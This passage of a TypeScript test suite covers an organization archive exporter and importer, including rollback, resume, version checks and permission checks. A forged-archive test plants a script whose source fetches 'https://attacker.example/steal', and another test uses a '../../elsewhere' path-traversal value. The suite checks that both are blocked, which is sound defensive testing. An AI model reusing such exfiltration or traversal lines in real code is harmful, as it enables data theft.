    expect((await dst.query(`SELECT count(*)::int n FROM api_key`)).rows[0].n).toBe(0);
  });

  it('a second import clashes on every id, remaps them all, and the copies point at each other', async () => {
    // The same archive again is refused unless it is asked for.
    await expect(
      importer().run({ archivePath, apply: true, log: () => undefined }),
    ).rejects.toThrow(/already imported/);
    const report = await importer().run({
      archivePath,
      apply: true,
      allowRepeat: true,
      log: () => undefined,
    });
    // The person who was deleted is not matched by email, so their id and username clash.
    expect(report.idClashes).toMatchObject({ items: 5, groups: 1, users: 1 });
    expect(report.renamedUsernames).toBe(1);
    expect(report.matched.users).toBeGreaterThanOrEqual(3); // they exist now, so they match by email
    const maps = (
      await dst.query(
        `SELECT id, data_json FROM item WHERE title = 'Alpha map' ORDER BY created_at`,
      )
    ).rows;
    expect(maps).toHaveLength(2);
    const second = maps.find((m) => m.id !== MAP_A)!;
    const copyOfLayers = (
      await dst.query(`SELECT id FROM item WHERE title = 'Alpha data' AND id <> $1`, [LAYERS_A])
    ).rows[0].id;
    expect(second.data_json.layers[0].itemId).toBe(copyOfLayers);
    const feats = await allFeatures(engineDst, copyOfLayers, 'parcels');
    expect(feats.size).toBe(counts.parcels);
    const folders = (
      await dst.query(`SELECT id, data_json FROM item WHERE title = 'A folder' AND id <> $1`, [
        FOLDER_A,
      ])
    ).rows;
    expect(folders[0].data_json.childItemIds.sort()).toEqual([copyOfLayers, second.id].sort());
  });

  it('refuses a damaged archive before writing anything', async () => {
    const bytes = readFileSync(archivePath);
    const reader = await ZipReader.open(archivePath);
    const victim = reader.entry(`items/${LAYERS_A}/layers/000-parcels.parquet`);
    await reader.close();
    const flipped = Buffer.from(bytes);
    const at = victim.offset + 30 + `items/${LAYERS_A}/layers/000-parcels.parquet`.length + 100;
    flipped[at] = flipped[at]! ^ 0xff;
    const bad = join(work, 'flipped.zip');
    writeFileSync(bad, flipped);
    const before = (await dst.query('SELECT count(*)::int n FROM item')).rows[0].n;
    await expect(
      importer().run({ archivePath: bad, apply: true, log: () => undefined }),
    ).rejects.toThrow(/damaged|checksum/i);
    const cut = join(work, 'cut.zip');
    writeFileSync(cut, bytes.subarray(0, bytes.length - 2000));
    await expect(
      importer().run({ archivePath: cut, apply: true, log: () => undefined }),
    ).rejects.toThrow(ArchiveError);
    expect((await dst.query('SELECT count(*)::int n FROM item')).rows[0].n).toBe(before);
  });

  it('rejects an archive written by a newer major version', async () => {
    expect(() => checkReadableVersion('2.0')).toThrow(/newer/);
    expect(checkReadableVersion('1.7')).toEqual({ major: 1, minor: 7 });
    const p = join(work, 'newer.zip');
    const z = new ZipWriter(p);
    await z.addBuffer(
      'manifest.json',
      JSON.stringify({
        format: ARCHIVE_FORMAT,
        version: '2.0',
        entries: [],
        layers: [],
        objects: [],
      }),
    );
    await z.finish();
    await expect(
      importer().run({ archivePath: p, apply: false, log: () => undefined }),
    ).rejects.toMatchObject({ code: 'newer_version' });
  });

  it('a failed import leaves nothing behind: items, people, groups, features and uploaded files are removed', async () => {
    const snapshot = async () =>
      (
        await dst.query(
          `SELECT (SELECT count(*) FROM item)::int i, (SELECT count(*) FROM "user")::int u, (SELECT count(*) FROM "group")::int g, (SELECT count(*) FROM observation)::int o, (SELECT count(*) FROM feature_attachment)::int a`,
        )
      ).rows[0];
    const before = await snapshot();
    const objectsBefore = dstObjects.size;
    // Free the ids first so this import would keep them, then fail on its second layer.
    let calls = 0;
    const real = engineDst.copyFeaturesCreate.bind(engineDst);
    const spy = jest.spyOn(engineDst, 'copyFeaturesCreate').mockImplementation(async (...args) => {
      calls += 1;
      if (calls === 3) throw new Error('disk full (test)');
      return real(...args);
    });
    try {
      await expect(
        importer().run({ archivePath, apply: true, allowRepeat: true, log: () => undefined }),
      ).rejects.toThrow('disk full (test)');
    } finally {
      spy.mockRestore();
    }
    expect(await snapshot()).toEqual(before);
    expect(dstObjects.size).toBe(objectsBefore);
    expect(dstDeleted.length).toBeGreaterThanOrEqual(6);
  });

  it('a build that was killed carries on from the items it had staged, and the archive is the same', async () => {
    const stateDir = join(work, 'state-resume');
    let staged = 0;
    await expect(
      buildArchive({
        source: sourceFor(prisma, engine, ORG_A),
        stateDir,
        zipPath: join(work, 'killed.zip'),
        afterItem: () => {
          staged += 1;
          if (staged === 3) throw new Error('killed');
        },
      }),
    ).rejects.toThrow('killed');
    const reads: string[] = [];
    const src2 = sourceFor(prisma, engine, ORG_A);
    const spied = {
      ...src2,
      layerFeatures: (i: string, l: string, t: boolean) => {
        reads.push(`${i}/${l}`);
        return src2.layerFeatures(i, l, t);
      },
    };
    const resumedPath = join(work, 'resumed.zip');
    const r = await buildArchive({ source: spied, stateDir, zipPath: resumedPath });
    expect(r.itemsResumed).toBe(3);
    expect(r.itemsStaged).toBe(3);
    expect(r.manifest.counts).toEqual(firstManifest.counts);
    expect(r.manifest.objects.map((o) => o.key)).toEqual(firstManifest.objects.map((o) => o.key));
    // The layers of items staged before the kill were not read again.
    const ordered = (
      await prisma.item.findMany({
        where: { orgId: ORG_A, deletedAt: null },
        orderBy: { id: 'asc' },
        select: { id: true },
      })
    ).map((x) => x.id);
    for (const done of ordered.slice(0, 3))
      expect(reads.some((x) => x.startsWith(done))).toBe(false);
    // And the resumed archive imports to the same thing.
    const report = await importer().run({
      archivePath: resumedPath,
      apply: false,
      log: () => undefined,
    });
    expect(report.willCreate.features).toBe(counts.parcels! + counts.visits! + counts.poi!);
  });

  it('works through the export job while the org is read only, and the finished zip is the archive', async () => {
    await src.query(`UPDATE organization SET state = 'read_only' WHERE id = $1`, [ORG_A]);
    const stored = new Map<string, Buffer>();
    const exports = new OrgExportService(prisma as unknown as PrismaService);
    const storage = {
      streamObject: async (key: string) => {
        const o = await openSrcObject(key);
        return { body: o.body, contentLength: o.size };
      },
      uploadExportArchive: async (orgId: string, path: string) => {
        const key = `org-export/o/${orgId}/00000000-0000-4000-8000-000000000001`;
        const dest = join(work, 'job-archive.zip');
        copyFileSync(path, dest);
        stored.set(key, readFileSync(dest));
        return { key, sizeBytes: stored.get(key)!.length };
      },
      deleteObject: async () => true,
    } as unknown as StorageService;
    const workRoot = join(work, 'worker');
    mkdirSync(workRoot);
    process.env.ORG_EXPORT_WORK_DIR = workRoot;
    try {
      await src.query(`DELETE FROM org_export`);
      const { export: row } = await exports.enqueue({
        orgId: ORG_A,
        requestedBy: ADMIN_A,
        scope: 'org',
        formats: ['archive'],
      });
      const job = await exports.claimNext();
      expect(job?.id).toBe(row.id); // a read-only org's export job is still claimed
      const worker = new OrgExportWorker(
        prisma as unknown as PrismaService,
        storage,
        engine,
        exports,
      );
      await worker.build(job!);
      const done = await prisma.orgExport.findUniqueOrThrow({ where: { id: row.id } });
      expect(done.status).toBe('ready');
      const zip = join(work, 'from-job.zip');
      writeFileSync(zip, stored.get(done.storageKey!)!);
      const reader = await ZipReader.open(zip);
      const manifest = await reader.json<{ format: string; counts: { items: number } }>(
        'manifest.json',
      );
      await reader.close();
      expect(manifest.format).toBe(ARCHIVE_FORMAT);
      expect(manifest.counts.items).toBe(6);
      // The staging directory is gone once the job ends.
      expect(readdirSync(workRoot)).toEqual([]);
      expect(existsSync(join(workRoot, `org-archive-${row.id}`))).toBe(false);
    } finally {
      delete process.env.ORG_EXPORT_WORK_DIR;
      await src.query(`UPDATE organization SET state = 'active' WHERE id = $1`, [ORG_A]);
    }
  });

  it('refuses a non-admin, and a demoted requester, for an archive job', async () => {
    const exports = new OrgExportService(prisma as unknown as PrismaService);
    const storage = {
      deleteObject: async () => true,
      uploadExportArchive: async () => {
        throw new Error('should not upload');
      },
    } as unknown as StorageService;
    await src.query(`DELETE FROM org_export`);
    const { export: row } = await exports.enqueue({
      orgId: ORG_A,
      requestedBy: VIEWER_A,
      scope: 'org',
      formats: ['archive'],
    });
    const job = await exports.claimNext();
    expect(job?.id).toBe(row.id);
    await new OrgExportWorker(prisma as unknown as PrismaService, storage, engine, exports).build(
      job!,
    );
    const done = await prisma.orgExport.findUniqueOrThrow({ where: { id: row.id } });
    expect(done.status).toBe('failed');
    expect(done.errorMessage).toMatch(/admin/i);
  });

  /** Copy an archive with some files changed, keeping its manifest in step. */
  async function forge(
    from: string,
    to: string,
    edit: (files: Map<string, Buffer>, manifest: Record<string, unknown>) => void,
  ): Promise<void> {
    const reader = await ZipReader.open(from);
    const files = new Map<string, Buffer>();
    try {
      for (const name of reader.entries.keys()) {
        if (name !== 'manifest.json') files.set(name, await reader.buffer(name, 512 * 1024 * 1024));
      }
      const manifest = JSON.parse((await reader.buffer('manifest.json')).toString('utf8'));
      edit(files, manifest);
      manifest.entries = [...files].map(([path, data]) => ({
        path,
        size: data.length,
        sha256: createHash('sha256').update(data).digest('hex'),
      }));
      const z = new ZipWriter(to);
      for (const [name, data] of files) await z.addBuffer(name, data);
      await z.addBuffer('manifest.json', JSON.stringify(manifest));
      await z.finish();
    } finally {
      await reader.close();
    }
  }

  const itemRows = async () =>
    (await dst.query('SELECT id FROM item ORDER BY id')).rows.map((r) => r.id as string);

  it('refuses an archive whose item data this portal would not accept if someone saved it', async () => {
    const forged = join(work, 'forged-unsafe.zip');
    await forge(archivePath, forged, (files) => {
      const name = `items/${MAP_A}/item.json`;
      const item = JSON.parse(files.get(name)!.toString('utf8'));
      item.data = { ...item.data, layers: [{ itemId: '../../elsewhere' }] };
      files.set(name, Buffer.from(JSON.stringify(item)));
    });
    const before = await itemRows();
    for (const apply of [false, true]) {
      await expect(
        importer().run({ archivePath: forged, apply, allowRepeat: true, log: () => undefined }),
      ).rejects.toMatchObject({
        code: 'unsafe',
        message: expect.stringMatching(/would not accept/),
      });
    }
    expect(await itemRows()).toEqual(before);
  });

  it('an imported script has no record of who wrote its code, so it waits for its owner before it runs on a schedule', async () => {
    const forged = join(work, 'forged-script.zip');
    const SCRIPT = '77777777-7777-4777-8777-777777777777';
    const GHOST = '66666666-6666-4666-8666-666666666666';
    await forge(archivePath, forged, (files, manifest) => {
      const folder = JSON.parse(files.get(`items/${FOLDER_A}/item.json`)!.toString('utf8'));
      const script = {
        ...folder,
        id: SCRIPT,
        type: 'script',
        title: 'Forged script',
        ownerId: ALICE_A,
        shares: [],
        layers: [],
        data: {
          source: 'await fetch("https://attacker.example/steal")',
          schedule: { mode: 'interval', everyMinutes: 5 },
          sourceEditedBy: ALICE_A,
          note: `item-file/o/${ORG_A}/${GHOST}`,
        },
      };
      files.set(`items/${SCRIPT}/item.json`, Buffer.from(JSON.stringify(script)));
      void manifest;
    });
    const report = await importer().run({
      archivePath: forged,
      apply: true,
      allowRepeat: true,
      log: () => undefined,
    });
    const row = (
      await dst.query(`SELECT id, owner_id, data_json FROM item WHERE title = 'Forged script'`)
    ).rows[0];
    expect(row).toBeDefined();
    // Alice exists here by email, so the script is owned by her, and the code is nobody's work yet.
    const owner = (await dst.query('SELECT email FROM "user" WHERE id = $1', [row.owner_id]))
      .rows[0];
    expect(owner.email).toBe('alice@example.test');
    expect(row.data_json.sourceEditedBy).toBeUndefined();
    expect(scheduledRunBlockedReason({ ownerId: row.owner_id, data: row.data_json })).toMatch(
      /owner needs to review and save/,
    );
    // The key it named is not in the archive, so the reference is cleared and said so.
    expect(JSON.stringify(row.data_json)).not.toContain(GHOST);
    expect(report.warnings.join('\n')).toMatch(/Forged script.*not in the archive/);
  });

  it('an imported collection that follows the map keeps its marker, and its map ticks arrive without a name and stay recorded', async () => {
    const forged = join(work, 'forged-marked-collection.zip');
    const MAP = '88888888-8888-4888-8888-888888888881';
    const COLLECTION = '88888888-8888-4888-8888-888888888882';
    const TICKED = '88888888-8888-4888-8888-888888888883';
    const UNTOUCHED = '88888888-8888-4888-8888-888888888884';
    await forge(archivePath, forged, (files, manifest) => {
      const folder = JSON.parse(files.get(`items/${FOLDER_A}/item.json`)!.toString('utf8'));
      const layer = (id: string, ticked: boolean) => ({
        id: `l-${id}`,
        source: { kind: 'data-layer', itemId: id, layerKey: 'sites' },
        interactions: ticked ? { editingEnabled: true } : {},
        ...(ticked ? { editableSetBy: ALICE_A } : {}),
      });
      const base = { ...folder, ownerId: ALICE_A, shares: [], layers: [] };
      files.set(
        `items/${MAP}/item.json`,
        Buffer.from(
          JSON.stringify({ ...base, id: MAP, type: 'map', title: 'Marked map', data: { layers: [layer(TICKED, true), layer(UNTOUCHED, false)] } }),
        ),
      );
      files.set(
        `items/${COLLECTION}/item.json`,
        Buffer.from(
          JSON.stringify({
            ...base,
            id: COLLECTION,
            type: 'data_collection',
            title: 'Marked collection',
            data: { mapId: MAP, layerMarks: 'map', collectorAccess: { actions: 'add-edit', rows: 'all' }, collectorAccessSetBy: ALICE_A },
          }),
        ),
      );
      void manifest;
    });
    await importer().run({ archivePath: forged, apply: true, allowRepeat: true, log: () => undefined });
    const map = (await dst.query(`SELECT id, data_json FROM item WHERE title = 'Marked map'`)).rows[0];
    const collection = (await dst.query(`SELECT data_json FROM item WHERE title = 'Marked collection'`)).rows[0];
    expect(collection.data_json.layerMarks).toBe('map');
    expect(collection.data_json.collectorAccessSetBy).toBeUndefined();
    const ticked = map.data_json.layers.find((l: { id: string }) => l.id === `l-${TICKED}`);
    const untouched = map.data_json.layers.find((l: { id: string }) => l.id === `l-${UNTOUCHED}`);
    expect(ticked.interactions.editingEnabled).toBe(true);
    expect(ticked.editableSetBy).toBeUndefined();
    expect(untouched.interactions.editingEnabled).not.toBe(true);
    // The ticked layer is in the collection's own record, which is what lets an unnamed tick lend.
    expect(collection.data_json.collectorMapLayers).toContain(`${TICKED}|sites`);
  });

  it('an imported collection keeps its per-layer forms: the layer id inside each key follows the layer when ids are remapped', async () => {
    const forged = join(work, 'forged-layer-forms.zip');
    const COLLECTION = '88888888-8888-4888-8888-888888888892';
    let layerTitle = '';
    await forge(archivePath, forged, (files) => {
      const folder = JSON.parse(files.get(`items/${FOLDER_A}/item.json`)!.toString('utf8'));
      layerTitle = folder.title;
      const base = { ...folder, ownerId: ALICE_A, shares: [], layers: [] };
      files.set(
        `items/${COLLECTION}/item.json`,
        Buffer.from(
          JSON.stringify({
            ...base,
            id: COLLECTION,
            type: 'data_collection',
            title: 'Layer forms collection',
            // The folder stands in for a layer item: any item of the archive is renumbered the same way.
            data: {
              targets: [{ dataLayerId: FOLDER_A, layerKey: 'sites' }],
              collectorAccess: { actions: 'add', rows: 'all' },
              layerForms: { [`${FOLDER_A}|sites`]: { formItemId: null }, [`${FOLDER_A}|valves`]: { formItemId: null } },
            },
          }),
        ),
      );
    });
    // The second run clashes with the first on every id, so every item is renumbered.
    await importer().run({ archivePath: forged, apply: true, allowRepeat: true, log: () => undefined });
    await importer().run({ archivePath: forged, apply: true, allowRepeat: true, log: () => undefined });
    const copies = (await dst.query(`SELECT id, data_json FROM item WHERE title = 'Layer forms collection'`)).rows;
    expect(copies).toHaveLength(2);
    const second = copies.find((c: { id: string }) => c.id !== COLLECTION)!;
    const layers = (await dst.query(`SELECT id FROM item WHERE title = $1 AND id <> $2`, [layerTitle, FOLDER_A])).rows;
    const target = second.data_json.targets[0].dataLayerId as string;
    expect(target).not.toBe(FOLDER_A);
    expect(layers.map((l: { id: string }) => l.id)).toContain(target);
    // The keys moved with the layer, and nothing is left pointing at the old id.
    expect(Object.keys(second.data_json.layerForms).sort()).toEqual([`${target}|sites`, `${target}|valves`]);
  });

  it('a killed import is removed by the next run, which then imports once', async () => {
    const forged = join(work, 'forged-killed.zip');
    await forge(archivePath, forged, (_files, manifest) => {
      manifest.createdAt = '2026-01-01T00:00:00.000Z'; // a different archive as far as the journal knows
    });
    const baseline = await itemRows();
    const first = await importer().run({
      archivePath: forged,
      apply: true,
      allowRepeat: true,
      log: () => undefined,
    });
    const afterFirst = await itemRows();
    const made = afterFirst.filter((id) => !baseline.includes(id));
    expect(made.length).toBe(first.result!.created.items);

    // The process dies after the rows and some features: the journal still says running,
    // with a heartbeat from long ago, and part of one layer is missing.
    await dst.query(
      `UPDATE org_import SET state = 'running', finished_at = NULL, heartbeat_at = now() - interval '1 hour'
       WHERE id = (SELECT id FROM org_import ORDER BY started_at DESC LIMIT 1)`,
    );
    const layerScope = (
      await dst.query(
        `SELECT scope FROM observation WHERE split_part(scope, ':', 2) = ANY($1::text[]) GROUP BY scope ORDER BY count(*) DESC LIMIT 1`,
        [made],
      )
    ).rows[0].scope as string;
    const removed = await dst.query(
      `DELETE FROM observation WHERE ctid IN (SELECT ctid FROM observation WHERE scope = $1 LIMIT 40)`,
      [layerScope],
    );
    expect(removed.rowCount).toBe(40);

    // A run that started a moment ago is left alone.
    await dst.query(`UPDATE org_import SET heartbeat_at = now() WHERE state = 'running'`);
    await expect(
      importer().run({ archivePath: forged, apply: true, log: () => undefined }),
    ).rejects.toThrow(/may still be running/);
    await dst.query(
      `UPDATE org_import SET heartbeat_at = now() - interval '1 hour' WHERE state = 'running'`,
    );

    // A dry run says what a rerun will do, and writes nothing.
    const dry = await importer().run({ archivePath: forged, apply: false, log: () => undefined });
    expect(dry.warnings.join('\n')).toMatch(/interrupted/);
    expect(await itemRows()).toEqual(afterFirst);

    const lines: string[] = [];
    const again = await importer().run({
      archivePath: forged,
      apply: true,
      log: (m) => lines.push(m),
    });
    expect(lines.join('\n')).toMatch(/interrupted/);
    // The same number of items as after the first complete import: not a second copy.
    // (The archive's own ids were taken by earlier tests, so the copies get fresh ids each time.)
    const afterAgain = await itemRows();
    expect(afterAgain).toHaveLength(afterFirst.length);
    expect(afterAgain.filter((id) => made.includes(id))).toHaveLength(0);
    expect(again.result!.created.items).toBe(first.result!.created.items);
    // Every layer is whole again, and none is doubled.
    const features = (
      await dst.query(
        `SELECT count(*)::int n FROM observation WHERE split_part(scope, ':', 2) = ANY($1::text[])`,
        [afterAgain.filter((id) => !afterFirst.includes(id))],
      )
    ).rows[0].n;
    expect(features).toBe(counts.parcels! + counts.visits! + counts.poi!);
    const states = (
      await dst.query(`SELECT state FROM org_import ORDER BY started_at DESC LIMIT 2`)
    ).rows.map((r) => r.state);
    expect(states).toEqual(['complete', 'rolled_back']);
  });

  it('names every uploaded file in the journal as it goes up, so a kill during uploads can be cleaned up', async () => {
    const forged = join(work, 'forged-uploads.zip');
    await forge(archivePath, forged, (_files, manifest) => {
      manifest.createdAt = '2026-02-02T00:00:00.000Z';
    });
    let uploads = 0;
    let seenInJournal = -1;
    const realUpload = fakeStorage.uploadLocalFile.bind(fakeStorage);
    const spy = jest.spyOn(fakeStorage, 'uploadLocalFile').mockImplementation(async (...args) => {
      uploads += 1;
      if (uploads === 4) {
        // Before the fourth file goes up, the first three are already named.
        seenInJournal = (
          await dst.query(
            `SELECT count(*)::int n FROM org_import_key k JOIN org_import i ON i.id = k.import_id
             WHERE i.state = 'running'`,
          )
        ).rows[0].n;
      }
      return realUpload(...args);
    });
    try {
      await importer().run({
        archivePath: forged,
        apply: true,
        allowRepeat: true,
        log: () => undefined,
      });
    } finally {
      spy.mockRestore();
    }
    expect(uploads).toBeGreaterThanOrEqual(4);
    expect(seenInJournal).toBe(3);
  });

  it('never deletes a later import when it cleans up a killed one that created nothing', async () => {
    const x = join(work, 'forged-kill-x.zip');
    const y = join(work, 'forged-kill-y.zip');
    await forge(archivePath, x, (_files, manifest) => {
      manifest.createdAt = '2026-06-06T00:00:00.000Z';
    });
    await forge(archivePath, y, (_files, manifest) => {
      manifest.createdAt = '2026-07-07T00:00:00.000Z';
    });
    // X is killed during its uploads: before its rows exist.
    const realUpload = fakeStorage.uploadLocalFile.bind(fakeStorage);
    let n = 0;
    const spy = jest.spyOn(fakeStorage, 'uploadLocalFile').mockImplementation(async (...args) => {
      n += 1;
      if (n === 2) throw new Error('killed');
      return realUpload(...args);
    });
    await expect(
      importer().run({ archivePath: x, apply: true, allowRepeat: true, log: () => undefined }),
    ).rejects.toThrow(/killed/);
    spy.mockRestore();
    const killedX = (
      await dst.query(
        `UPDATE org_import SET state = 'running', finished_at = NULL, heartbeat_at = now() - interval '1 hour'
         WHERE id = (SELECT id FROM org_import ORDER BY started_at DESC LIMIT 1)
         RETURNING id, created`,
      )
    ).rows[0];
    // The journal names nothing it did not make.
    for (const k of ['userIds', 'groupIds', 'itemIds', 'scopes', 'mapIconIds']) {
      expect(killedX.created[k] ?? []).toEqual([]);
    }

    // Y, a fresher export of the same organization, imports in full.
    const yr = await importer().run({
      archivePath: y,
      apply: true,
      allowRepeat: true,
      log: () => undefined,
    });
    const afterY = await itemRows();
    const featuresOf = async () =>
      (await dst.query(`SELECT count(*)::int n FROM observation`)).rows[0].n as number;
    const featuresAfterY = await featuresOf();

    // Rerunning X, then a resume run, both clean X's journal and leave Y whole.
    await importer().run({ archivePath: x, apply: true, allowRepeat: true, log: () => undefined });
    await importer().run({
      archivePath: y,
      apply: true,
      allowRepeat: true,
      resume: true,
      log: () => undefined,
    });
    const afterAll = await itemRows();
    for (const id of afterY) expect(afterAll).toContain(id);
    expect(afterAll.length).toBeGreaterThanOrEqual(afterY.length + yr.result!.created.items);
    expect(await featuresOf()).toBeGreaterThanOrEqual(featuresAfterY);
    expect(
      (await dst.query('SELECT state FROM org_import WHERE id = $1', [killedX.id])).rows[0].state,
    ).toBe('rolled_back');
  });

  it('lists a killed import of another archive, and removes it only with resume', async () => {
    const other = join(work, 'forged-other.zip');
    await forge(archivePath, other, (_files, manifest) => {
      manifest.createdAt = '2026-03-03T00:00:00.000Z';
    });
    const third = join(work, 'forged-third.zip');
    await forge(archivePath, third, (_files, manifest) => {
      manifest.createdAt = '2026-04-04T00:00:00.000Z';
    });
    const before = await itemRows();
    const r = await importer().run({
      archivePath: other,
      apply: true,
      allowRepeat: true,
      log: () => undefined,
    });
    const afterOther = await itemRows();
    expect(afterOther.length).toBe(before.length + r.result!.created.items);
    const killed = (
      await dst.query(
        `UPDATE org_import SET state = 'running', finished_at = NULL, heartbeat_at = now() - interval '1 hour'
         WHERE id = (SELECT id FROM org_import ORDER BY started_at DESC LIMIT 1) RETURNING id`,
      )
    ).rows[0].id as string;

    // A different archive: the dry run names the killed run, and applying without --resume leaves it.
    const dry = await importer().run({ archivePath: third, apply: false, log: () => undefined });
    expect(dry.warnings.join('\n')).toContain(killed);
    expect(dry.warnings.join('\n')).toMatch(/--resume/);
    const t = await importer().run({ archivePath: third, apply: true, log: () => undefined });
    expect(t.warnings.join('\n')).toContain(killed);
    expect(
      (await dst.query('SELECT state FROM org_import WHERE id = $1', [killed])).rows[0].state,
    ).toBe('running');
    const afterThird = await itemRows();
    expect(afterThird.length).toBe(afterOther.length + t.result!.created.items);

    // With --resume the other run's leftovers are removed.
    const fourth = join(work, 'forged-fourth.zip');
    await forge(archivePath, fourth, (_files, manifest) => {
      manifest.createdAt = '2026-05-05T00:00:00.000Z';
    });
    const f = await importer().run({
      archivePath: fourth,
      apply: true,
      resume: true,
      log: () => undefined,
    });
    expect(
      (await dst.query('SELECT state FROM org_import WHERE id = $1', [killed])).rows[0].state,
    ).toBe('rolled_back');
    const afterFourth = await itemRows();
    expect(afterFourth.length).toBe(
      afterThird.length - r.result!.created.items + f.result!.created.items,
    );
    expect(
      afterFourth.filter((id) => afterOther.includes(id) && !before.includes(id)),
    ).toHaveLength(0);
  });
});
